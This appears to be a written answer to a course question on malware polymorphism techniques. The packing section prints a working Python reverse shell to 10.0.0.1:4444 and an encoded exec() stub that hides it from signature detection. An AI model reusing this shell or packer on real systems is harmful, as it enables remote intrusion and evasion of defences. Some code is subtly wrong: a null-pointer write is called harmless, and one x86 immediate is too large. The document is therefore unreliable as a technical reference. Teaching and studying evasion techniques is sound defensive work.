# Question B: Polymorphism Techniques

Malware polymorphism refers to techniques that mutate the code or data of a malicious program while preserving its underlying functionality, thereby defeating signature-based detection. Below are four commonly used polymorphic techniques, each with a description and a short code example.

---

## 1. Instruction Substitution

### Description

Instruction substitution replaces a given instruction with a semantically equivalent one. The produced binary performs the exact same operation but has a different byte-level representation. This technique is typically applied at the assembly level. Many instructions have multiple equivalent forms — for example, adding zero, shifting by zero, or using XOR instead of subtraction for zeroing a register. A polymorphic engine maintains a rule table mapping original instructions to their equivalents and selects a random one during mutation.

### Example

**Original code (x86 assembly):**
```asm
xor eax, eax        ; EAX = 0
```

**Substituted equivalent (one of many):**
```asm
sub eax, eax        ; EAX = 0  (same effect, different opcode)
```

Another common substitution in C-level pseudocode:

**Original:**
```c
int result = a - b;
```

**Substituted:**
```c
int result = a + (~b + 1);  // Two's-complement equivalence
```

Both compute the same mathematical result, but the generated machine code will differ in opcode and operands.

---

## 2. Dead Code Insertion (Junk Code Insertion)

### Description

This technique inserts instructions or blocks of code that have no effect on the program's observable behavior into the original code. The junk code does not alter any registers, memory locations, or program flags that are later read by the legitimate code flow. Common forms include self-modifying dummy calculations, writes to unused memory locations, or branches that always take the same path. Static analysis tools may be confused by the noise, and even dynamic analysis will expend cycles executing irrelevant instructions without detecting a difference in behavior.

### Example

**Original C code:**
```c
int encrypt_key() {
    int key = 0xDEADBEEF;
    return key;
}
```

**After dead code insertion:**
```c
int encrypt_key() {
    int key = 0xDEADBEEF;
    int junk1 = 42 * 137 + 89 - 89;   // Computed but never used
    char *p = (char *)0x0;             // Dangling pointer, never dereferenced
    *p = 0;                            // (hypothetically harmless in this context)
    // Actual key assignment unaffected
    return key;
}
```

At the assembly level, extra push/pop sequences or NOP sleds are frequently inserted:

```asm
; Original
mov eax, 0xDEADBEEF

; After junk insertion
push ebp
mov ebp, esp
push 0x12345678        ; Unused value pushed and left on stack
pop ecx                ; Popped into a register that is never read
push 0x9ABCDEF01
pop edx
mov eax, 0xDEADBEEF
pop ebp
ret
```

---

## 3. Control Flow Flattening (Control Flow Jumbling)

### Description

Control flow flattening restructures the logical order of basic blocks by replacing the natural control flow (sequential execution, simple conditionals, loops) with an artificial dispatcher loop. All the original basic blocks are flattened into a single flat list, and a switch-style dispatcher (often using a state variable) decides which block to execute next. The resulting control-flow graph has a dramatically different shape from the original — the graph's dominator tree, loop structure, and branch patterns are all altered — yet the functional behavior is preserved. This defeats static analysis tools that rely on control-flow analysis, as well as pattern-matching engines.

### Example

**Original C code (simple control flow):**
```c
int process(int input) {
    if (input > 0) {
        return input * 2;
    } else {
        return input - 10;
    }
}
```

**After control flow flattening (pseudocode):**
```c
int process(int input) {
    int state = 0;
    int result;
    while (1) {
        switch (state) {
            case 0:                     // Entry block
                if (input > 0) state = 1;
                else                 state = 2;
                break;
            case 1:                     // "input > 0" branch
                result = input * 2;
                state = 3;             // Exit block
                break;
            case 2:                     // "input <= 0" branch
                result = input - 10;
                state = 3;
                break;
            case 3:                     // Exit / return block
                return result;
        }
    }
}
```

The original had a single conditional branch (two-way). The flattened version has a loop with a multi-way dispatch — the control-flow graph is substantially different, but the input-output behavior is identical.

---

## 4. Encryption / Packing of Code Sections

### Description

This technique encrypts the payload (the actual malicious code or data) with a symmetric cipher (such as XOR, AES, or RC4) and embeds a small decryption stub at the beginning of the program. At runtime, the stub decrypts the payload in memory and transfers execution to it. Because the encrypted blob changes on each mutation (different keys, different cipher choices), every generated variant has a distinct binary signature despite running the same payload. This is one of the most widely used polymorphic and packing techniques in practice.

### Example

**Original plaintext payload (Python pseudocode for the payload):**
```python
# This is the malicious payload (e.g., a reverse shell)
def payload():
    import socket
    s = socket.socket()
    s.connect(("10.0.0.1", 4444))
    import os; os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
    os.system("/bin/sh")
```

**Mutant variant with XOR encryption and stub:**
```python
import base64, zlib

ENCRYPTED_PAYLOAD = (
    base64.b64encode(
        zlib.compress(
            xor_encrypt(payload_source, key=0xA5)  # XOR with varying key
        )
    ).decode()
)

DECRYPTION_STUB = f"""
key = 0xA5
import base64, zlib
raw = zlib.decompress(base64.b64decode(r'{ENCRYPTED_PAYLOAD}'))
decrypted = bytes([b ^ key for b in raw])
exec(decrypted)
"""
# Write DECRYPTION_STUB to a .py file (or compile to binary)
```

A different mutation might use AES instead of XOR, or a different XOR key (e.g., `0x3F`), producing a completely different binary blob for `ENCRYPTED_PAYLOAD` and a different `DECRYPTION_STUB`, even though the decrypted payload is identical.

---

## Summary Table

| # | Technique              | What Changes                                | What Stays the Same            |
|---|------------------------|---------------------------------------------|--------------------------------|
| 1 | Instruction Substitution | Machine opcodes and operands                | Semantic behavior of each instruction |
| 2 | Dead Code Insertion    | Added no-op or unreachable instructions     | Effect on registers, memory, and return values |
| 3 | Control Flow Flattening | Control-flow graph shape (basic-block layout) | Input-output behavior (data flow)    |
| 4 | Encryption / Packing   | Encrypted payload bytes and decryption stub | Decrypted payload content          |
